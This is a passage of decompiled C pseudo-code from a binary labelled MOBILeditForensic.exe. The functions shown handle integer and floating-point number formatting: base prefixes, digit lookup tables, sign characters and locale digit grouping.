      pppppppcVar1 = (char *******)((longlong)pppppppcVar7 + local_c8);
      do {
        uVar11 = uVar11 - (longlong)(char)uVar14;
        iVar13 = iVar13 + 1;
        pppppppcVar3 = (char *******)((longlong)pppppppcVar7 + 1);
        if ((char *******)((longlong)pppppppcVar7 + 1) == pppppppcVar1) {
          pppppppcVar3 = pppppppcVar7;
        }
        pppppppcVar7 = pppppppcVar3;
        uVar14 = (ulonglong)*(char *)pppppppcVar7;
      } while (uVar14 < uVar11);
    }
    local_17c = local_17c + iVar13;
    local_168[0] = iVar13;
  }
  if ((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0')) {
    local_180[0] = '\0';
  }
  else {
    local_180[0] = '\x01';
  }
  local_128 = (char *****)local_158;
  local_118 = local_160;
  local_110 = (char *****)&local_178;
  local_108 = local_180;
  local_100 = &local_17c;
  local_f8 = local_168;
  local_f0 = (char ****)local_138;
  local_e8 = (char *******)&local_d8;
  local_e0 = &param_5;
  local_120 = param_4;
  if (local_180[0] == '\0') {
    FUN_14042c2f0(param_1,param_2,local_17c,param_4,'\x02',(longlong *)&local_128);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar7 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042d66f;
    pppppppcVar7 = (char *******)local_d8[-1];
    lVar8 = (longlong)local_d8 - (longlong)pppppppcVar7;
  }
  else {
    FUN_1404391a0((longlong *)&local_128,param_1,param_2);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar7 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042d66f;
    pppppppcVar7 = (char *******)local_d8[-1];
    lVar8 = (longlong)local_d8 - (longlong)pppppppcVar7;
  }
  if (0x1f < lVar8 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_14042d66f:
  thunk_FUN_140e3676c(pppppppcVar7);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie
// WARNING: Type propagation algorithm not settling


/* [VA: 0x14042d700 | MOBILeditForensic.exe.c:688015] */
longlong *
FUN_14042d700(longlong *param_1,undefined8 *param_2,ulonglong param_3,int *param_4,longlong param_5)

{
  char *******pppppppcVar1;
  char cVar2;
  char *****pppppcVar3;
  char *******pppppppcVar4;
  _Locimp *p_Var5;
  facet *pfVar6;
  undefined8 *puVar7;
  char *******pppppppcVar8;
  longlong lVar9;
  int iVar10;
  ulonglong uVar11;
  int iVar12;
  int iVar13;
  ulonglong uVar14;
  undefined1 auStackY_1b8 [32];
  byte local_188 [8];
  char local_180 [4];
  int local_17c;
  char *****local_178;
  undefined8 uStack_170;
  int local_168 [2];
  ulonglong local_160;
  char *****local_158 [2];
  char ******local_148;
  _Locimp *p_Stack_140;
  int local_138;
  char *****local_128;
  int *local_120;
  ulonglong *local_118;
  char *****local_110;
  char *local_108;
  int *local_100;
  int *local_f8;
  char *****local_f0;
  char *******local_e8;
  longlong *local_e0;
  char *******local_d8;
  undefined8 uStack_d0;
  longlong local_c8;
  ulonglong uStack_c0;
  char *******local_b8;
  undefined8 uStack_b0;
  longlong local_a8;
  ulonglong uStack_a0;
  undefined1 local_98 [65];
  undefined1 local_57 [15];
  ulonglong local_48;
  
  local_48 = DAT_143526600 ^ (ulonglong)auStackY_1b8;
  iVar13 = 0;
  cVar2 = (char)param_4[2];
  local_160 = param_3;
  if (cVar2 == 'c') {
    if (0xff < param_3 + 0x80) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("integral cannot be stored in char");
    }
    *(undefined1 *)((longlong)param_4 + 0xb) = 0;
    local_b8 = *(char ********)param_4;
    uStack_b0 = *(undefined8 *)(param_4 + 2);
    local_a8 = CONCAT44(local_a8._4_4_,param_4[4]);
    local_188[0] = (byte)param_3;
    if (((char)param_4[2] != '\0') && ((char)param_4[2] != 'c')) {
      local_138 = param_4[4];
      local_148 = (char ******)local_b8;
      p_Stack_140 = (_Locimp *)uStack_b0;
      FUN_14042c900(param_1,param_2,local_188[0],(int *)&local_148,param_5);
      return param_1;
    }
    local_178 = (char *****)local_188;
    uStack_170 = 1;
    p_Stack_140 = (_Locimp *)0x1;
    local_148 = (char ******)local_178;
    FUN_140423f80(param_1,param_2,(longlong *)&local_148,(int *)&local_b8);
    return param_1;
  }
  if (*(char *)((longlong)param_4 + 10) == '\0') {
    *(undefined1 *)((longlong)param_4 + 10) = 2;
  }
  iVar10 = 10;
  iVar12 = 2;
  if (cVar2 == 'B') {
LAB_14042d814:
    iVar10 = 2;
  }
  else if (cVar2 == 'X') {
LAB_14042d806:
    iVar10 = 0x10;
  }
  else {
    if (cVar2 == 'b') goto LAB_14042d814;
    if (cVar2 == 'o') {
      iVar10 = 8;
    }
    else if (cVar2 == 'x') goto LAB_14042d806;
  }
  FUN_140427860(&local_148,local_98,local_57,param_3,iVar10);
  local_158[0] = (char *****)local_98;
  local_17c = (int)local_148 - (int)local_158[0];
  if ((longlong)local_160 < 0) {
    local_158[0] = (char *****)(local_98 + 1);
  }
  else if (*(char *)((longlong)param_4 + 10) != '\x02') {
    local_17c = local_17c + 1;
  }
  pppppcVar3 = local_158[0];
  if ((char)param_4[2] == 'X') {
    for (; (char ******)pppppcVar3 != local_148; pppppcVar3 = (char *****)((longlong)pppppcVar3 + 1)
        ) {
      if ((byte)(*(char *)pppppcVar3 + 0x9fU) < 0x1a) {
        *(char *)pppppcVar3 = *(char *)pppppcVar3 + -0x20;
      }
    }
  }
  local_178 = (char *****)0x0;
  uStack_170 = 0;
  if (*(char *)((longlong)param_4 + 0xb) != '\0') {
    cVar2 = (char)param_4[2];
    if (cVar2 == 'B') {
      local_178 = (char *****)&DAT_141cf0f50;
LAB_14042d91a:
      uStack_170 = 2;
    }
    else {
      if (cVar2 == 'X') {
        local_178 = (char *****)&DAT_141cf0f58;
        goto LAB_14042d91a;
      }
      if (cVar2 == 'b') {
        local_178 = (char *****)&DAT_141cf0f4c;
        goto LAB_14042d91a;
      }
      if (cVar2 == 'o') {
        if (local_160 == 0) goto LAB_14042d8ce;
        local_178 = (char *****)&DAT_1418febb0;
        uStack_170 = 1;
        iVar12 = 1;
      }
      else {
        if (cVar2 == 'x') {
          local_178 = (char *****)&DAT_141cf0f54;
          goto LAB_14042d91a;
        }
LAB_14042d8ce:
        local_178 = (char *****)0x0;
        uStack_170 = 0;
        iVar12 = 0;
      }
    }
    local_17c = local_17c + iVar12;
  }
  local_168[0] = 0;
  uStack_d0 = 0;
  local_c8 = 0;
  uStack_c0 = 0xf;
  local_d8 = (char *******)0x0;
  if ((char)param_4[3] != '\0') {
    if (param_5 == 0) {
      p_Var5 = std::locale::_Init(true);
      p_Stack_140 = p_Var5;
    }
    else {
      p_Var5 = *(_Locimp **)(param_5 + 8);
      p_Stack_140 = p_Var5;
      (**(code **)(*(longlong *)p_Var5 + 8))(p_Var5);
    }
    pfVar6 = FUN_1404336d0((longlong)&local_148);
    (**(code **)(*(longlong *)pfVar6 + 0x28))(pfVar6,&local_b8);
    if (0xf < uStack_c0) {
      pppppppcVar8 = local_d8;
      if ((0xfff < uStack_c0 + 1) &&
         (pppppppcVar8 = (char *******)local_d8[-1],
         (char *)0x1f < (char *)((longlong)local_d8 + (-8 - (longlong)pppppppcVar8)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pppppppcVar8);
    }
    local_d8 = local_b8;
    uStack_d0 = uStack_b0;
    local_c8 = local_a8;
    uStack_c0 = uStack_a0;
    local_a8 = 0;
    uStack_a0 = 0xf;
    local_b8 = (char *******)((ulonglong)local_b8 & 0xffffffffffffff00);
    if ((p_Var5 != (_Locimp *)0x0) &&
       (puVar7 = (undefined8 *)(**(code **)(*(longlong *)p_Var5 + 0x10))(p_Var5),
       puVar7 != (undefined8 *)0x0)) {
      (**(code **)*puVar7)(puVar7,1);
    }
    pppppppcVar8 = (char *******)&local_d8;
    if (0xf < uStack_c0) {
      pppppppcVar8 = local_d8;
    }
    uVar11 = (longlong)local_148 - (longlong)local_158[0];
    if ((local_c8 != 0) && (uVar14 = (ulonglong)*(char *)pppppppcVar8, uVar14 < uVar11)) {
      pppppppcVar1 = (char *******)((longlong)pppppppcVar8 + local_c8);
      do {
        uVar11 = uVar11 - (longlong)(char)uVar14;
        iVar13 = iVar13 + 1;
        pppppppcVar4 = (char *******)((longlong)pppppppcVar8 + 1);
        if ((char *******)((longlong)pppppppcVar8 + 1) == pppppppcVar1) {
          pppppppcVar4 = pppppppcVar8;
        }
        pppppppcVar8 = pppppppcVar4;
        uVar14 = (ulonglong)*(char *)pppppppcVar8;
      } while (uVar14 < uVar11);
    }
    local_17c = local_17c + iVar13;
    local_168[0] = iVar13;
  }
  if ((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0')) {
    local_180[0] = '\0';
  }
  else {
    local_180[0] = '\x01';
  }
  local_128 = (char *****)local_148;
  local_118 = &local_160;
  local_110 = (char *****)&local_178;
  local_108 = local_180;
  local_100 = &local_17c;
  local_f8 = local_168;
  local_f0 = (char *****)local_158;
  local_e8 = (char *******)&local_d8;
  local_e0 = &param_5;
  local_120 = param_4;
  if (local_180[0] == '\0') {
    FUN_14042c460(param_1,param_2,local_17c,param_4,'\x02',(longlong *)&local_128);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar8 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042db30;
    pppppppcVar8 = (char *******)local_d8[-1];
    lVar9 = (longlong)local_d8 - (longlong)pppppppcVar8;
  }
  else {
    FUN_1404393b0((longlong *)&local_128,param_1,param_2);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar8 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042db30;
    pppppppcVar8 = (char *******)local_d8[-1];
    lVar9 = (longlong)local_d8 - (longlong)pppppppcVar8;
  }
  if (0x1f < lVar9 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_14042db30:
  thunk_FUN_140e3676c(pppppppcVar8);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie
// WARNING: Type propagation algorithm not settling


/* [VA: 0x14042dbc0 | MOBILeditForensic.exe.c:688280] */
longlong *
FUN_14042dbc0(longlong *param_1,undefined8 *param_2,ulonglong param_3,int *param_4,longlong param_5)

{
  char *******pppppppcVar1;
  char cVar2;
  char *******pppppppcVar3;
  _Locimp *p_Var4;
  facet *pfVar5;
  undefined8 *puVar6;
  char *******pppppppcVar7;
  longlong lVar8;
  int iVar9;
  char *****pppppcVar10;
  ulonglong uVar11;
  int iVar12;
  int iVar13;
  ulonglong uVar14;
  undefined1 auStackY_1b8 [32];
  byte local_188 [8];
  char local_180 [4];
  int local_17c;
  char *****local_178;
  undefined8 uStack_170;
  int local_168 [4];
  char ******local_158;
  _Locimp *p_Stack_150;
  int local_148;
  ulonglong local_138;
  char ****local_130;
  char *****local_128;
  int *local_120;
  ulonglong *local_118;
  char *****local_110;
  char *local_108;
  int *local_100;
  int *local_f8;
  char ****local_f0;
  char *******local_e8;
  longlong *local_e0;
  char *******local_d8;
  undefined8 uStack_d0;
  longlong local_c8;
  ulonglong uStack_c0;
  char *******local_b8;
  undefined8 uStack_b0;
  longlong local_a8;
  ulonglong uStack_a0;
  char ****local_98 [8];
  undefined1 local_57 [15];
  ulonglong local_48;
  
  local_48 = DAT_143526600 ^ (ulonglong)auStackY_1b8;
  iVar13 = 0;
  cVar2 = (char)param_4[2];
  local_138 = param_3;
  if (cVar2 == 'c') {
    if (0x7f < param_3) {
                    // WARNING: Subroutine does not return
      FUN_14043e170("integral cannot be stored in char");
    }
    *(undefined1 *)((longlong)param_4 + 0xb) = 0;
    local_b8 = *(char ********)param_4;
    uStack_b0 = *(undefined8 *)(param_4 + 2);
    local_a8 = CONCAT44(local_a8._4_4_,param_4[4]);
    local_188[0] = (byte)param_3;
    if (((char)param_4[2] != '\0') && ((char)param_4[2] != 'c')) {
      local_148 = param_4[4];
      local_158 = (char ******)local_b8;
      p_Stack_150 = (_Locimp *)uStack_b0;
      FUN_14042c900(param_1,param_2,local_188[0],(int *)&local_158,param_5);
      return param_1;
    }
    local_178 = (char *****)local_188;
    uStack_170 = 1;
    p_Stack_150 = (_Locimp *)0x1;
    local_158 = (char ******)local_178;
    FUN_140423f80(param_1,param_2,(longlong *)&local_158,(int *)&local_b8);
    return param_1;
  }
  if (*(char *)((longlong)param_4 + 10) == '\0') {
    *(undefined1 *)((longlong)param_4 + 10) = 2;
  }
  iVar9 = 10;
  iVar12 = 2;
  if (cVar2 == 'B') {
LAB_14042dccb:
    iVar9 = 2;
  }
  else if (cVar2 == 'X') {
LAB_14042dcbd:
    iVar9 = 0x10;
  }
  else {
    if (cVar2 == 'b') goto LAB_14042dccb;
    if (cVar2 == 'o') {
      iVar9 = 8;
    }
    else if (cVar2 == 'x') goto LAB_14042dcbd;
  }
  FUN_140427ab0((longlong *)&local_158,local_98,(longlong)local_57,param_3,iVar9);
  local_130 = (char ****)local_98;
  local_17c = (int)local_158 - (int)local_130;
  if (*(char *)((longlong)param_4 + 10) != '\x02') {
    local_17c = local_17c + 1;
  }
  if ((char)param_4[2] == 'X') {
    for (pppppcVar10 = local_98; (char ******)pppppcVar10 != local_158;
        pppppcVar10 = (char *****)((longlong)pppppcVar10 + 1)) {
      if ((byte)(*(char *)pppppcVar10 + 0x9fU) < 0x1a) {
        *(char *)pppppcVar10 = *(char *)pppppcVar10 + -0x20;
      }
    }
  }
  local_178 = (char *****)0x0;
  uStack_170 = 0;
  if (*(char *)((longlong)param_4 + 0xb) != '\0') {
    cVar2 = (char)param_4[2];
    if (cVar2 == 'B') {
      local_178 = (char *****)&DAT_141cf0f50;
LAB_14042ddb6:
      uStack_170 = 2;
    }
    else {
      if (cVar2 == 'X') {
        local_178 = (char *****)&DAT_141cf0f58;
        goto LAB_14042ddb6;
      }
      if (cVar2 == 'b') {
        local_178 = (char *****)&DAT_141cf0f4c;
        goto LAB_14042ddb6;
      }
      if (cVar2 == 'o') {
        if (local_138 == 0) goto LAB_14042dd69;
        local_178 = (char *****)&DAT_1418febb0;
        uStack_170 = 1;
        iVar12 = 1;
      }
      else {
        if (cVar2 == 'x') {
          local_178 = (char *****)&DAT_141cf0f54;
          goto LAB_14042ddb6;
        }
LAB_14042dd69:
        local_178 = (char *****)0x0;
        uStack_170 = 0;
        iVar12 = 0;
      }
    }
    local_17c = local_17c + iVar12;
  }
  local_168[0] = 0;
  uStack_d0 = 0;
  local_c8 = 0;
  uStack_c0 = 0xf;
  local_d8 = (char *******)0x0;
  if ((char)param_4[3] != '\0') {
    if (param_5 == 0) {
      p_Var4 = std::locale::_Init(true);
      p_Stack_150 = p_Var4;
    }
    else {
      p_Var4 = *(_Locimp **)(param_5 + 8);
      p_Stack_150 = p_Var4;
      (**(code **)(*(longlong *)p_Var4 + 8))(p_Var4);
    }
    pfVar5 = FUN_1404336d0((longlong)&local_158);
    (**(code **)(*(longlong *)pfVar5 + 0x28))(pfVar5,&local_b8);
    if (0xf < uStack_c0) {
      pppppppcVar7 = local_d8;
      if ((0xfff < uStack_c0 + 1) &&
         (pppppppcVar7 = (char *******)local_d8[-1],
         (char *)0x1f < (char *)((longlong)local_d8 + (-8 - (longlong)pppppppcVar7)))) {
                    // WARNING: Subroutine does not return
        _invalid_parameter_noinfo_noreturn();
      }
      thunk_FUN_140e3676c(pppppppcVar7);
    }
    local_d8 = local_b8;
    uStack_d0 = uStack_b0;
    local_c8 = local_a8;
    uStack_c0 = uStack_a0;
    local_a8 = 0;
    uStack_a0 = 0xf;
    local_b8 = (char *******)((ulonglong)local_b8 & 0xffffffffffffff00);
    if ((p_Var4 != (_Locimp *)0x0) &&
       (puVar6 = (undefined8 *)(**(code **)(*(longlong *)p_Var4 + 0x10))(p_Var4),
       puVar6 != (undefined8 *)0x0)) {
      (**(code **)*puVar6)(puVar6,1);
    }
    pppppppcVar7 = (char *******)&local_d8;
    if (0xf < uStack_c0) {
      pppppppcVar7 = local_d8;
    }
    uVar11 = (longlong)local_158 - (longlong)local_130;
    if ((local_c8 != 0) && (uVar14 = (ulonglong)*(char *)pppppppcVar7, uVar14 < uVar11)) {
      pppppppcVar1 = (char *******)((longlong)pppppppcVar7 + local_c8);
      do {
        uVar11 = uVar11 - (longlong)(char)uVar14;
        iVar13 = iVar13 + 1;
        pppppppcVar3 = (char *******)((longlong)pppppppcVar7 + 1);
        if ((char *******)((longlong)pppppppcVar7 + 1) == pppppppcVar1) {
          pppppppcVar3 = pppppppcVar7;
        }
        pppppppcVar7 = pppppppcVar3;
        uVar14 = (ulonglong)*(char *)pppppppcVar7;
      } while (uVar14 < uVar11);
    }
    local_17c = local_17c + iVar13;
    local_168[0] = iVar13;
  }
  if ((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0')) {
    local_180[0] = '\0';
  }
  else {
    local_180[0] = '\x01';
  }
  local_128 = (char *****)local_158;
  local_118 = &local_138;
  local_110 = (char *****)&local_178;
  local_108 = local_180;
  local_100 = &local_17c;
  local_f8 = local_168;
  local_f0 = (char ****)&local_130;
  local_e8 = (char *******)&local_d8;
  local_e0 = &param_5;
  local_120 = param_4;
  if (local_180[0] == '\0') {
    FUN_14042c5d0(param_1,param_2,local_17c,param_4,'\x02',(longlong *)&local_128);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar7 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042dfce;
    pppppppcVar7 = (char *******)local_d8[-1];
    lVar8 = (longlong)local_d8 - (longlong)pppppppcVar7;
  }
  else {
    FUN_140439600((longlong *)&local_128,param_1,param_2);
    if (uStack_c0 < 0x10) {
      return param_1;
    }
    pppppppcVar7 = local_d8;
    if (uStack_c0 + 1 < 0x1000) goto LAB_14042dfce;
    pppppppcVar7 = (char *******)local_d8[-1];
    lVar8 = (longlong)local_d8 - (longlong)pppppppcVar7;
  }
  if (0x1f < lVar8 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_14042dfce:
  thunk_FUN_140e3676c(pppppppcVar7);
  return param_1;
}


/* [VA: 0x14042e060 | MOBILeditForensic.exe.c:688538] */
undefined8 *
FUN_14042e060(undefined8 *param_1,undefined1 *param_2,longlong param_3,undefined8 *param_4,
             char param_5,uint param_6,undefined8 *param_7)

{
  char cVar1;
  char cVar2;
  char *pcVar3;
  int iVar4;
  longlong lVar5;
  int iVar6;
  char *pcVar7;
  char *pcVar8;
  ulonglong uVar9;
  char *pcVar10;
  
  iVar6 = 0;
  pcVar10 = (char *)*param_4;
  iVar4 = 0;
  pcVar3 = (char *)param_1;
  pcVar8 = pcVar10;
  if (0 < (int)param_6) {
    uVar9 = (ulonglong)param_6;
    pcVar3 = pcVar10;
    do {
      iVar4 = iVar4 + *pcVar3;
      pcVar8 = pcVar3 + 1;
      if (pcVar3 + 1 == pcVar10 + param_4[1]) {
        iVar6 = iVar6 + 1;
        pcVar8 = pcVar3;
      }
      pcVar3 = pcVar8;
      uVar9 = uVar9 - 1;
      pcVar8 = pcVar3;
    } while (uVar9 != 0);
  }
  pcVar10 = (char *)(param_3 - iVar4);
  for (; param_2 != pcVar10; param_2 = param_2 + 1) {
    cVar1 = *param_2;
    if ((ulonglong)param_7[3] < param_7[2] + 1) {
      (**(code **)*param_7)(param_7);
    }
    pcVar3 = (char *)param_7[2];
    pcVar3[param_7[1]] = cVar1;
    param_7[2] = param_7[2] + 1;
  }
  if ((int)param_6 < 1) {
    *param_1 = param_7;
  }
  else {
    do {
      iVar4 = iVar6 + -1;
      if (iVar6 < 1) {
        pcVar8 = pcVar8 + -1;
        iVar4 = iVar6;
      }
      iVar6 = iVar4;
      if ((ulonglong)param_7[3] < param_7[2] + 1) {
        (**(code **)*param_7)(param_7);
      }
      pcVar3 = (char *)param_7[2];
      pcVar3[param_7[1]] = param_5;
      lVar5 = param_7[2] + 1;
      param_7[2] = lVar5;
      cVar1 = *pcVar8;
      for (pcVar7 = pcVar10; pcVar7 != pcVar10 + cVar1; pcVar7 = pcVar7 + 1) {
        cVar2 = *pcVar7;
        if ((ulonglong)param_7[3] < lVar5 + 1U) {
          (**(code **)*param_7)(param_7);
        }
        pcVar3 = (char *)param_7[2];
        pcVar3[param_7[1]] = cVar2;
        param_7[2] = param_7[2] + 1;
        lVar5 = param_7[2];
      }
      param_6 = param_6 - 1;
      pcVar10 = pcVar10 + *pcVar8;
    } while (0 < (int)param_6);
    *param_1 = param_7;
  }
  return (undefined8 *)pcVar3;
}


/* [VA: 0x14042e200 | MOBILeditForensic.exe.c:688623] */
undefined8 * FUN_14042e200(undefined8 *param_1,undefined8 *param_2,char param_3,char param_4)

{
  if (param_4 == '\0') {
    if (param_3 == '\x01') {
      if ((ulonglong)param_2[3] < param_2[2] + 1) {
        (**(code **)*param_2)(param_2);
      }
      *(undefined1 *)(param_2[1] + param_2[2]) = 0x2b;
    }
    else {
      if (param_3 != '\x03') goto LAB_14042e28e;
      if ((ulonglong)param_2[3] < param_2[2] + 1) {
        (**(code **)*param_2)(param_2);
      }
      *(undefined1 *)(param_2[1] + param_2[2]) = 0x20;
    }
  }
  else {
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    *(undefined1 *)(param_2[1] + param_2[2]) = 0x2d;
  }
  param_2[2] = param_2[2] + 1;
LAB_14042e28e:
  *param_1 = param_2;
  return param_1;
}


/* [VA: 0x14042e2a0 | MOBILeditForensic.exe.c:688655] */
void FUN_14042e2a0(uint param_1,uint param_2,longlong param_3)

{
  longlong lVar1;
  uint uVar2;
  uint uVar3;
  ulonglong uVar4;
  
  uVar4 = 0;
  uVar3 = 0;
  uVar2 = param_2;
  if (param_1 != 1) {
    do {
      param_2 = uVar2 / 100;
      lVar1 = param_1 - uVar4;
      uVar3 = (int)uVar4 + 2;
      uVar4 = (ulonglong)uVar3;
      *(undefined2 *)(lVar1 + -2 + param_3) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar2 % 100) * 2);
      uVar2 = param_2;
    } while (uVar3 < param_1 - 1);
  }
  if (uVar3 < param_1) {
    *(char *)((ulonglong)((param_1 - uVar3) - 1) + param_3) =
         (char)param_2 + (char)((ulonglong)param_2 / 10) * -10 + '0';
  }
  return;
}


/* [VA: 0x14042e350 | MOBILeditForensic.exe.c:688689] */
void FUN_14042e350(uint param_1,uint param_2,char *param_3)

{
  longlong lVar1;
  ulonglong uVar2;
  uint uVar3;
  ulonglong uVar4;
  
  uVar2 = (ulonglong)param_1;
  uVar4 = 0;
  for (; 9999 < param_2; param_2 = param_2 / 10000) {
    *(undefined2 *)(param_3 + uVar2 + (-2 - uVar4)) =
         *(undefined2 *)
          (
          "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
          + ((param_2 % 10000) % 100) * 2);
    *(undefined2 *)(param_3 + uVar2 + (-4 - uVar4)) =
         *(undefined2 *)
          (
          "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
          + ((param_2 % 10000) / 100) * 2);
    uVar4 = (ulonglong)((int)uVar4 + 4);
  }
  uVar3 = param_2;
  if (99 < param_2) {
    uVar3 = param_2 / 100;
    lVar1 = uVar2 - uVar4;
    uVar4 = (ulonglong)((int)uVar4 + 2);
    *(undefined2 *)(param_3 + lVar1 + -2) =
         *(undefined2 *)
          (
          "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
          + (param_2 % 100) * 2);
  }
  if (uVar3 < 10) {
    *param_3 = (char)uVar3 + '0';
    return;
  }
  *(undefined2 *)(param_3 + (uVar2 - uVar4) + -2) =
       *(undefined2 *)
        (
        "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
        + uVar3 * 2);
  return;
}


/* [VA: 0x14042e460 | MOBILeditForensic.exe.c:688737] */
void FUN_14042e460(uint param_1,char *param_2)

{
  ulonglong uVar1;
  uint uVar2;
  uint uVar3;
  char *pcVar4;
  longlong lVar5;
  
  if (param_1 == 0) {
    builtin_strncpy(param_2,"000000000",9);
    return;
  }
  lVar5 = 2;
  pcVar4 = param_2 + 5;
  do {
    uVar1 = (ulonglong)param_1;
    uVar3 = (uint)(uVar1 / 10000);
    uVar2 = param_1 + uVar3 * -10000;
    *(undefined2 *)(pcVar4 + 2) =
         *(undefined2 *)
          (
          "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
          + (uVar2 % 100) * 2);
    *(undefined2 *)pcVar4 =
         *(undefined2 *)
          (
          "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
          + (uVar2 / 100) * 2);
    lVar5 = lVar5 + -1;
    pcVar4 = pcVar4 + -4;
    param_1 = uVar3;
  } while (lVar5 != 0);
  *param_2 = (char)(uVar1 / 10000) + '0';
  return;
}


/* [VA: 0x14042e500 | MOBILeditForensic.exe.c:688776] */
undefined8 *
FUN_14042e500(undefined8 *param_1,char *param_2,char *param_3,ulonglong param_4,uint param_5)

{
  longlong lVar1;
  undefined1 auVar2 [16];
  undefined1 auVar3 [16];
  undefined1 auVar4 [16];
  undefined1 auVar5 [16];
  undefined1 auVar6 [16];
  undefined1 auVar7 [16];
  undefined1 auVar8 [16];
  undefined1 auVar9 [16];
  undefined1 auVar10 [16];
  byte bVar11;
  byte *pbVar12;
  uint uVar13;
  ulonglong uVar14;
  ulonglong uVar15;
  byte *pbVar16;
  byte *pbVar17;
  byte bVar18;
  uint uVar19;
  uint uVar20;
  byte *pbVar21;
  undefined8 *puVar22;
  uint uVar23;
  ulonglong uVar24;
  size_t _Size;
  ulonglong uVar25;
  longlong lVar26;
  byte *pbVar27;
  ulonglong uVar28;
  char cVar29;
  ulonglong uVar30;
  uint uVar31;
  int iVar32;
  bool bVar33;
  
  if (param_4 == 0) {
    pbVar21 = (byte *)(longlong)(int)((param_5 != 0) + 1 + param_5);
    if ((longlong)pbVar21 <= (longlong)param_3 - (longlong)param_2) {
      *param_2 = '0';
      pbVar27 = (byte *)(param_2 + 1);
      if (param_5 != 0) {
        *pbVar27 = 0x2e;
        pbVar27 = (byte *)(param_2 + 2);
        pbVar21 = pbVar27;
        memset(pbVar27,0x30,(ulonglong)param_5);
        pbVar27 = pbVar27 + param_5;
      }
      *param_1 = pbVar27;
      *(undefined4 *)(param_1 + 1) = 0;
      return (undefined8 *)pbVar21;
    }
LAB_14042ea96:
    *param_1 = param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    uVar30 = param_4 & 0xfffffffffffff;
    uVar13 = (uint)(param_4 >> 0x34);
    pbVar21 = (byte *)param_1;
    pbVar27 = (byte *)param_2;
    if (uVar13 == 0) {
      uVar31 = 0xfffffbce;
LAB_14042e798:
      if (pbVar27 == (byte *)param_3) goto LAB_14042ea96;
      *pbVar27 = 0x30;
      pbVar27 = pbVar27 + 1;
    }
    else {
      uVar31 = uVar13 - 0x433;
      bVar33 = false;
      uVar30 = uVar30 | 0x10000000000000;
      if ((int)uVar31 < -0x34) goto LAB_14042e798;
      if ((int)uVar31 < 0) {
        uVar19 = 0;
        cVar29 = 'x';
        iVar32 = 1;
      }
      else {
        uVar19 = uVar13 - 0x424 >> 4;
        cVar29 = (char)uVar19 * '\x10' + 'x';
        uVar13 = (uVar19 * 0x134410 >> 0x12) + 0x19;
        pbVar21 = (byte *)(ulonglong)uVar13;
        iVar32 = uVar13 / 9 - 1;
        if (iVar32 < 0) goto LAB_14042e798;
      }
      pbVar17 = (byte *)(ulonglong)uVar19;
      uVar28 = uVar30 << 8;
      bVar18 = (cVar29 - (char)uVar31) + 0x88;
      do {
        lVar26 = (longlong)(int)((uint)(ushort)(&DAT_141cefb20)[(longlong)pbVar17] + iVar32);
        auVar2._8_8_ = 0;
        auVar2._0_8_ = *(ulonglong *)(&DAT_142f80820 + lVar26 * 0x18);
        auVar5._8_8_ = 0;
        auVar5._0_8_ = uVar28;
        auVar3._8_8_ = 0;
        auVar3._0_8_ = *(ulonglong *)(&DAT_142f80828 + lVar26 * 0x18);
        auVar6._8_8_ = 0;
        auVar6._0_8_ = uVar28;
        uVar14 = SUB168(auVar3 * auVar6,0);
        auVar4._8_8_ = 0;
        auVar4._0_8_ = *(ulonglong *)(&DAT_142f80830 + lVar26 * 0x18);
        auVar7._8_8_ = 0;
        auVar7._0_8_ = uVar28;
        uVar15 = SUB168(auVar4 * auVar7,0);
        uVar14 = uVar15 + SUB168(auVar3 * auVar6,8) +
                 (ulonglong)(SUB168(auVar2 * auVar5,8) + uVar14 < uVar14);
        uVar24 = SUB168(auVar4 * auVar7,8) + (ulonglong)(uVar14 < uVar15);
        bVar11 = bVar18 & 0x3f;
        uVar25 = uVar14 >> bVar11 | uVar24 << 0x40 - bVar11;
        auVar8._8_8_ = 0;
        auVar8._0_8_ = uVar25;
        uVar24 = uVar24 >> (bVar18 & 0x3f);
        auVar9._8_8_ = 0;
        auVar9._0_8_ = uVar25;
